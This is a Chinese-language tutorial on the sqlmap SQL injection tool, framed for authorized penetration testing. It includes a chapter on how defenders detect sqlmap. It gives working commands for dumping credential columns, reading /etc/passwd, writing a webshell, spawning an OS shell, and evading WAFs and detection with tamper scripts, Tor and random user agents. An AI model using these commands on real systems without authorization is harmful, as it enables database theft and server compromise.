---
tags:
  - 上课
published: 2026-11-20
title: SQL注入工具SQLmap的使用
category: 渗透测试
---
# sqlmap

**版本说明**：本教程基于 sqlmap 1.9.x / 2.0 开发版编写，部分 2.0 特性（如 `--nosql`、自动 WAF 绕过、Huffman 检索）以官方 CHANGELOG 为准。使用前请确认版本：`sqlmap --version`。


## 第一章 认识 sqlmap：它是什么，以及为什么需要理解原理

### 1.1 定位与边界

sqlmap 是一款开源的自动化 SQL 注入检测与利用工具，支持 MySQL、Oracle、PostgreSQL、Microsoft SQL Server 等主流数据库，能够自动识别注入类型、枚举数据库结构、提取数据，并在特定条件下执行文件读写和操作系统命令。

但“自动化”不等于“无需理解”。sqlmap 的价值不在于替你“一键拿下”目标，而在于将你从重复的请求构造和响应比对中解放出来，让你把精力集中在判断注入上下文、选择合适的技术路径、以及解读结果上。一个不理解注入原理的使用者，面对 sqlmap 的报错和交互提示时往往束手无策；而理解原理的人，能够从 sqlmap 的输出中读出关键信息，并据此做出下一步决策。

### 1.2 它检测的六种注入技术

sqlmap 的检测引擎围绕六类注入技术展开，理解这六类技术是读懂 sqlmap 输出的前提：

| 技术代号 | 全称 | 核心原理 | 适用场景 |
|---|---|---|---|
| **B** | Boolean-based blind | 构造真/假条件，根据页面响应差异推断数据 | 页面无回显、无报错，但真假条件响应不同 |
| **E** | Error-based | 利用数据库报错信息回显数据 | 应用开启了详细错误显示 |
| **U** | Union query-based | 通过 `UNION SELECT` 将恶意查询结果合并到正常回显中 | 页面有明确回显位，且列数、类型可确定 |
| **S** | Stacked queries | 用分号分隔执行多条 SQL 语句 | 数据库驱动支持多语句执行（如 MySQL 的 PDO 非预处理模式） |
| **T** | Time-based blind | 通过 `SLEEP()` 等延迟函数判断条件真假 | 页面真假响应无差异，最后的“盲注”手段 |
| **Q** | Inline queries | 将子查询嵌入原语句中执行 | 特定上下文下的辅助技术 |

sqlmap 默认会依次尝试 `BEUST`，你可以用 `--technique=BEU` 等方式指定只使用其中某几种，以减少请求量或规避特定技术的触发条件。

### 1.3 法律与伦理前提

sqlmap 是渗透测试工具，不是“黑客工具”。**未经授权对目标使用 sqlmap 可能构成违法行为**。本教程的所有技术内容，均以“已获得明确书面授权的安全测试”为前提。在实际工作中，应先确认授权范围、测试时间窗口、允许使用的技术强度（`--risk` 等级），并保留完整的操作日志。


## 第二章 安装与环境准备

### 2.1 安装方式

**Kali Linux（推荐）** ：sqlmap 已预装，终端直接输入 `sqlmap` 即可启动。

**其他 Linux 发行版**：
```bash
# 方式一：包管理器
sudo apt install sqlmap

# 方式二：pip（需 Python 3.6+）
pip install sqlmap

# 方式三：从源码克隆（获取最新开发版）
git clone https://github.com/sqlmapproject/sqlmap.git
cd sqlmap
python sqlmap.py --version
```

**Windows**：从官方 GitHub 仓库下载压缩包，解压后通过命令提示符进入目录，运行 `python sqlmap.py`。建议将 Python 加入 PATH 以便直接调用。

**Docker**（适合隔离环境）：
```bash
docker pull sqlmapproject/sqlmap
docker run --rm -it sqlmapproject/sqlmap -u "http://target/?id=1"
```

### 2.2 首次运行前的建议配置

sqlmap 无需复杂的配置文件，核心行为通过命令行参数控制。但有几项设置建议在正式测试前完成：

- **代理设置**：如果你需要通过 Burp Suite 观察 sqlmap 的请求，使用 `--proxy=http://127.0.0.1:8080`。这同时也是调试注入 payload 是否按预期发出的有效手段。
- **自动应答**：`--batch` 让 sqlmap 对所有交互提示采用默认选项，适合脚本化或无人值守场景。初次学习时建议先不加 `--batch`，观察 sqlmap 在每一步询问什么、为什么询问。
- **输出目录**：`--output-dir=/path/to/results` 将结果集中保存，便于回溯和生成报告。


## 第三章 目标指定：sqlmap 如何“看到”一个请求

sqlmap 的输入不只是一个 URL。真实场景中的注入点可能藏在 POST 体、Cookie、HTTP 头，或者需要从 Burp 的请求文件中加载。准确指定目标，是后续一切操作的基础。

### 3.1 六种目标来源

| 方式            | 参数                                    | 典型场景                             |
| ------------- | ------------------------------------- | -------------------------------- |
| 直接 URL        | `-u "http://target/page?id=1"`        | GET 参数注入，最常用                     |
| 从文件加载 HTTP 请求 | `-r request.txt`                      | 从 Burp 保存的原始请求文件加载，保留全部请求头和 body |
| 从 Burp 日志加载   | `-l burp.log`                         | 批量加载代理日志中的请求                     |
| 批量 URL 文件     | `-m urls.txt`                         | 每行一个 URL，适合批量扫描                  |
| Google Dork   | `-g "inurl:php?id="`                  | 从搜索引擎结果获取目标（需谨慎，可能触及第三方系统）       |
| 直接连数据库        | `-d "mysql://user:pass@host:port/db"` | 绕过 Web 层，直接测试数据库（需已有凭据）          |

**教学要点**：`-r` 是最值得优先掌握的加载方式。它让你可以把 Burp 中捕获的完整请求直接交给 sqlmap，保留了 Cookie、认证头、Content-Type 等所有上下文，避免了手工拼凑参数时遗漏关键信息。

### 3.2 POST 与自定义请求方法

```bash
sqlmap -u "http://target/login.php" --data="username=admin&password=test" --method=POST
```

`--data` 隐式将请求方法切换为 POST；`--method` 用于强制指定 PUT、PATCH 等非标准方法。

### 3.3 Cookie 与 HTTP 头注入

当注入点位于 Cookie 或自定义 HTTP 头中时：

```bash
# Cookie 中的参数注入（用 * 标记注入位置）
sqlmap -u "http://target/page" --cookie="session=abc; uid=1*"

# 自定义头部注入
sqlmap -u "http://target/page" --headers="X-Forwarded-For: 1.1.1.1*"
```

`*` 是 sqlmap 的注入位置标记符，告诉工具“只测试这个参数”，避免对无关参数发起探测，减少噪音和请求量。

### 3.4 指定测试参数：`-p` 的价值

默认情况下 sqlmap 会测试它识别到的所有参数。但生产环境中，某些参数的注入测试可能触发业务异常或产生大量垃圾数据。`-p` 让你将测试范围精确限定在可疑参数上：

```bash
sqlmap -u "http://target/page?id=1&category=news&page=2" -p id
```

这不仅提高效率，也是负责任测试的基本要求。


## 第四章 检测与注入技术控制

### 4.1 `--level` 与 `--risk`：检测深度与侵入性的权衡

这两个参数是 sqlmap 使用中最容易被误解的：

- **`--level`（1–5，默认 1）** ：控制测试的**覆盖面**。等级越高，sqlmap 检查的参数越多（从 GET/POST 扩展到 Cookie、User-Agent、Referer），尝试的 payload 变体也越多。
- **`--risk`（1–3，默认 1）** ：控制测试的**侵入性**。`risk=2` 会增加基于重查询的 payload（如时间盲注中较大的 `SLEEP` 值、`OR` 型 payload）；`risk=3` 可能包含 `UPDATE`、`DELETE` 等会修改数据的测试。

**实践原则**：从 `--level=1 --risk=1` 开始。如果未检测到注入但你有合理怀疑，再逐步提高 `--level`。**永远不要在生产环境未经批准的情况下使用 `--risk=3`**。

### 4.2 强制指定 DBMS 与 OS

当你已经从指纹或报错中推断出后端数据库类型时，用 `--dbms` 可以跳过猜测阶段，直接使用对应语法的 payload：

```bash
sqlmap -u "http://target/page?id=1" --dbms=mysql
sqlmap -u "http://target/page?id=1" --dbms=mssql --os=windows
```

这能显著减少无效请求，也避免 sqlmap 用错误数据库的语法“乱试”而产生噪音。

### 4.3 页面比较与布尔判断的精细控制

在布尔盲注中，sqlmap 需要判断“真”和“假”的页面差异。默认的相似度算法在动态页面上可能失效。此时可以用以下参数“教”sqlmap 如何判断：

| 参数 | 用途 |
|---|---|
| `--string="Welcome"` | 指定“真”页面中必然出现的字符串 |
| `--not-string="Invalid"` | 指定“假”页面中必然出现的字符串 |
| `--regexp="user=\w+"` | 用正则匹配“真”页面的特征 |
| `--code=200` | 以 HTTP 状态码作为判断依据 |

这些参数在 sqlmap 自动判断不稳定时，是恢复检测能力的关键手段。

### 4.4 注入位置的手动标记

除了 `*`，sqlmap 还支持 `--prefix` 和 `--suffix` 来手动构造 payload 的前后缀。这在注入点被包裹在引号、括号中，或需要闭合特定语法结构时非常有用：

```bash
sqlmap -u "http://target/page?id=1" --prefix="')" --suffix=" AND ('1'='1"
```

这相当于告诉 sqlmap：“你生成的 payload 会被插入到这两个字符串之间。”


## 第五章 数据枚举：从数据库名到一行记录

这是 sqlmap 最常用的功能链条，建议按“由粗到细”的顺序逐步推进，而不是一开始就 `--dump-all`。

### 5.1 信息检索的标准顺序

```bash
# 第 1 步：当前上下文
sqlmap -u "URL" --current-user --current-db --hostname --is-dba

# 第 2 步：枚举数据库列表
sqlmap -u "URL" --dbs

# 第 3 步：枚举指定库的表
sqlmap -u "URL" -D target_db --tables

# 第 4 步：枚举指定表的列
sqlmap -u "URL" -D target_db -T users --columns

# 第 5 步：导出指定列的数据（不是整表）
sqlmap -u "URL" -D target_db -T users -C username,password --dump
```

每一步的输出都为下一步提供决策依据。`--is-dba` 的结果决定了后续能否尝试文件读写或命令执行；`--current-db` 的结果通常就是最值得优先枚举的库。

### 5.2 数据导出的格式与策略

`--dump` 默认输出到终端，同时在 `~/.sqlmap/output/` 下保存 SQLite 格式的结果。可以指定 CSV：

```bash
sqlmap -u "URL" -D db -T users --dump --dump-format=CSV
```

**性能提示**：在盲注场景下，枚举大量数据会产生极多请求。sqlmap 2.0 引入了 Huffman 集合检索（每个字符所需请求更少）和 keyset 分页，默认启用；若目标不稳定，可用 `--no-huffman` 回退。此外，`--threads`（默认 1，建议 3–5）可以并行化盲注中的独立取值请求，但过高会增加被 WAF 限速的风险。

### 5.3 避免“全量导出”的陷阱

`--dump-all` 会导出所有数据库的所有表，产生巨量请求和输出，且极容易触发告警。在绝大多数授权测试中，只导出**证明漏洞存在所必需的最小数据集**（如 `users` 表中的 `username,password` 两列，或 `information_schema` 中的表名列表）是更专业的做法。用 `--exclude-sysdbs` 排除系统库，也是一种减少噪音的常见做法。


## 第六章 高级利用：文件读写与命令执行

当 `--is-dba` 为真、且数据库和配置满足条件时，sqlmap 可以进一步探索漏洞的影响面。

### 6.1 读取服务器文件

```bash
sqlmap -u "URL" --file-read="/etc/passwd"
sqlmap -u "URL" --file-read="C:\Windows\win.ini"
```

文件内容会下载到本地输出目录。能否成功取决于数据库进程的操作系统权限和文件系统权限。MySQL 的 `LOAD_FILE()` 通常受 `secure_file_priv` 限制；MSSQL 的 `BULK INSERT` 条件相对宽松。

### 6.2 写入文件（包括 WebShell）

```bash
sqlmap -u "URL" --file-write="local_shell.php" --file-dest="/var/www/html/shell.php"
```

写入 WebShell 需要：数据库进程对目标目录有写权限、知道 Web 根目录的绝对路径、且文件内容不会被应用层过滤。这是高影响操作，**仅在获得明确授权且确有业务必要性时执行**，并在测试结束后清理写入的文件。

### 6.3 操作系统命令执行

```bash
sqlmap -u "URL" --os-cmd="whoami"
sqlmap -u "URL" --os-shell
```

`--os-cmd` 执行单条命令；`--os-shell` 启动交互式 shell。这一功能在 MySQL 上通常依赖 UDF（用户自定义函数）提权，在 MSSQL 上依赖 `xp_cmdshell` 的启用状态。实际成功率受数据库版本、权限、安全配置的多重限制，不应被视为“必然可达”的能力。

### 6.4 SQL Shell 与自定义查询

当你想脱离 sqlmap 的预设流程、直接执行任意 SQL 时：

```bash
sqlmap -u "URL" --sql-shell
# 或一次性查询
sqlmap -u "URL" --sql-query="SELECT user, authentication_string FROM mysql.user"
```

`--sql-shell` 是验证理解、探索数据库结构的有力工具，尤其当自动枚举因权限或过滤而失败时。


## 第七章 WAF 绕过：Tamper 脚本的机制与策略

### 7.1 Tamper 的本质

Tamper 脚本不改变注入的**语义**，只改变 payload 的**表面形式**——大小写、空格表示、编码、等价操作符——目的是让 WAF 的正则或语法分析无法识别其为恶意 SQL。

sqlmap 启动时会加载 `tamper/` 目录下的脚本。使用时通过 `--tamper=脚本名` 指定，多个脚本按从左到右的顺序**依次**作用于 payload。

### 7.2 按过滤类型选择脚本

| 过滤特征 | 推荐脚本 | 变换示例 |
|---|---|---|
| 空格被拦截 | `space2comment` | `SELECT * FROM` → `SELECT/**/***/FROM` |
| 关键字大小写敏感 | `randomcase` | `UNION SELECT` → `UnIoN SeLeCt` |
| `=` 被过滤 | `equaltolike` | `id=1` → `id LIKE 1` |
| `>` 被过滤 | `between` | `id>1` → `id BETWEEN 1 AND ...` |
| 引号被过滤 | `apostrophenullencode` / `apostrophemask` | `'` → `%00%27` / UTF-8 全角引号 |
| 需要整体编码 | `charencode` / `charunicodeencode` | 每个字符 URL 编码 / Unicode 编码 |

以上脚本的说明和变换逻辑在多个实战手册中均有收录。

### 7.3 组合策略与顺序原则

```bash
sqlmap -u "URL" --tamper="randomcase,space2comment,equaltolike"
```

脚本顺序有实际影响：先 `randomcase` 再 `space2comment`，与反过来执行，中间产物不同，最终 payload 也可能不同。**建议从单个脚本开始测试**，观察是否恢复注入；无效再逐步叠加。盲目堆叠多个脚本可能引入语法错误或产生目标无法解析的 payload。

### 7.4 sqlmap 2.0 的自动 WAF 绕过

2.0 版本引入了一个值得注意的变化：当 sqlmap 识别到 WAF 并发现普通 payload 被拦截后，会自动丢弃扫描器指纹，尝试适合该 WAF 的 tamper 脚本，并保留第一个使注入恢复的脚本。这降低了手工试错的成本，但**不应替代你对目标过滤机制的理解**——自动绕过失败时，仍然需要人工分析拦截原因并选择或编写脚本。

### 7.5 编写自定义 Tamper（入门）

当现有脚本无法覆盖目标特有的过滤规则时，可以编写自定义脚本。最小结构如下：

```python
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

def dependencies():
    pass

def tamper(payload, **kwargs):
    if payload:
        payload = payload.replace("=", " LIKE ")
        payload = payload.replace("AND", "&&")
    return payload
```

将文件放入 `tamper/` 目录，用 `--tamper=文件名` 加载。关键约束：变换必须保持 SQL 语义等价，且输出必须是确定性的（同样输入产生同样输出），否则会导致 sqlmap 的检测逻辑失效。


## 第八章 性能、隐蔽性与实战工作流

### 8.1 控制请求节奏

| 参数 | 作用 | 使用场景 |
|---|---|---|
| `--delay=1` | 每次请求间隔秒数 | 避免触发速率限制或 WAF |
| `--timeout=10` | 单请求超时 | 目标响应慢或网络不稳定 |
| `--retries=2` | 超时重试次数 | 同上 |
| `--threads=3` | 并发数 | 盲注提速，但需权衡隐蔽性 |

`--delay` 是最直接的隐蔽性手段，代价是测试时间线性增加。

### 8.2 随机化指纹

```bash
sqlmap -u "URL" --random-agent
```

sqlmap 的默认 User-Agent 包含 “sqlmap” 字符串，是防守方最直接的检测特征之一。`--random-agent` 从预设列表中随机选择，降低基于 UA 的规则命中率。但更彻底的隐蔽需要结合 `--proxy` 使用住宅代理或 Tor（`--tor`），同时注意 `--random-agent` 本身也可能被行为分析识别。

### 8.3 批量与爬虫模式

```bash
# 从 URL 列表批量检测
sqlmap -m urls.txt --batch --level=2 --dbs

# 爬取站点并自动测试发现的链接
sqlmap -u "http://target/" --crawl=3 --batch
```

`--crawl` 从起始 URL 开始递归爬取，`--crawl-exclude` 可排除登出链接等不应测试的路径。批量模式下务必配合 `--batch`，否则交互提示会阻塞流程。

### 8.4 一个可复用的授权测试工作流

```text
1. 信息收集：确认目标范围、技术栈、WAF 存在性
2. 手动探测（可选）：用 Burp 或 curl 发送单引号、AND 1=1/1=2，观察响应
3. 基础检测：sqlmap -r request.txt --batch --level=1 --risk=1
4. 解读输出：记录注入类型、DBMS、当前用户/库、是否 DBA
5. 最小化枚举：--current-db → --tables → --columns → -C 指定列 --dump
6. 按需深入：若授权允许且有必要，评估 --file-read / --os-cmd 的可行性
7. 清理与报告：移除写入的文件、记录完整请求/响应证据、给出修复建议
```


## 第九章 防御视角：sqlmap 留下了什么痕迹

理解检测面，既是防守方的工作，也能反过来帮助你在授权测试中评估自己的操作是否“过于吵闹”。

### 9.1 可被检测的信号

- **User-Agent**：默认 UA 中的 `sqlmap/` 是签名级特征，Suricata 等 IDS 有现成规则匹配 `sqlmap/` 字符串。
- **请求模式**：短时间内对同一参数发送大量语义相近但表面不同的 payload；布尔盲注中成对的“真/假”请求；时间盲注中周期性出现的 `SLEEP` 延迟。
- **语法特征**：URL 或 body 中出现 `UNION SELECT`、`information_schema`、`SLEEP(`、`BENCHMARK(`、`/**/` 穿插关键字等结构。
- **访问路径**：爬虫模式下对不存在路径的高频 404 请求。

### 9.2 对防守方的建议（也是测试者的检查清单）

- 在 WAF/IDS 规则中同时匹配**已知工具签名**和**SQL 语法结构异常**，不要仅依赖 UA。
- 对数据库账户实施最小权限原则：Web 应用连接数据库的账户不应具有 `FILE`、`SUPER`、`xp_cmdshell` 等权限。
- 关闭生产环境的详细数据库报错回显——这直接消除 error-based 注入的利用条件。
- 监控 `information_schema` 的异常查询频率和 `SLEEP`/`BENCHMARK` 类函数的调用。


## 附录：高频参数速查

| 类别 | 参数 | 一句话说明 |
|---|---|---|
| 目标 | `-u` / `-r` / `-m` | URL / 请求文件 / 批量 URL 列表 |
| 请求 | `--data` / `--cookie` / `--headers` | POST 体 / Cookie / 自定义头 |
| 注入位置 | `-p` / `*` | 指定参数 / 在请求中标记注入点 |
| 检测控制 | `--level` / `--risk` | 覆盖面 1–5 / 侵入性 1–3 |
| 技术选择 | `--technique=BEUST` | 限定使用的注入技术 |
| 信息枚举 | `--dbs` / `--tables` / `--columns` / `--dump` | 库 / 表 / 列 / 数据 |
| 上下文 | `--current-user` / `--current-db` / `--is-dba` | 当前用户 / 当前库 / 是否 DBA |
| 文件 | `--file-read` / `--file-write` | 读文件 / 写文件 |
| 命令 | `--os-cmd` / `--os-shell` | 单条命令 / 交互 shell |
| 绕过 | `--tamper=脚本名` | 加载 tamper 脚本 |
| 隐蔽 | `--random-agent` / `--delay` / `--proxy` | 随机 UA / 请求间隔 / 代理 |
| 自动化 | `--batch` | 非交互模式 |


**写在最后**：sqlmap 的参数很多，但核心链条只有一条：**准确指定目标 → 正确解读检测结果 → 按最小必要原则枚举 → 在授权边界内评估影响**。把这条链条走通，比记住几十个冷门参数更有价值。遇到 sqlmap 输出不符合预期时，优先回到“它看到了什么请求、它在比对什么响应”这两个问题上，而不是急于叠加更多参数。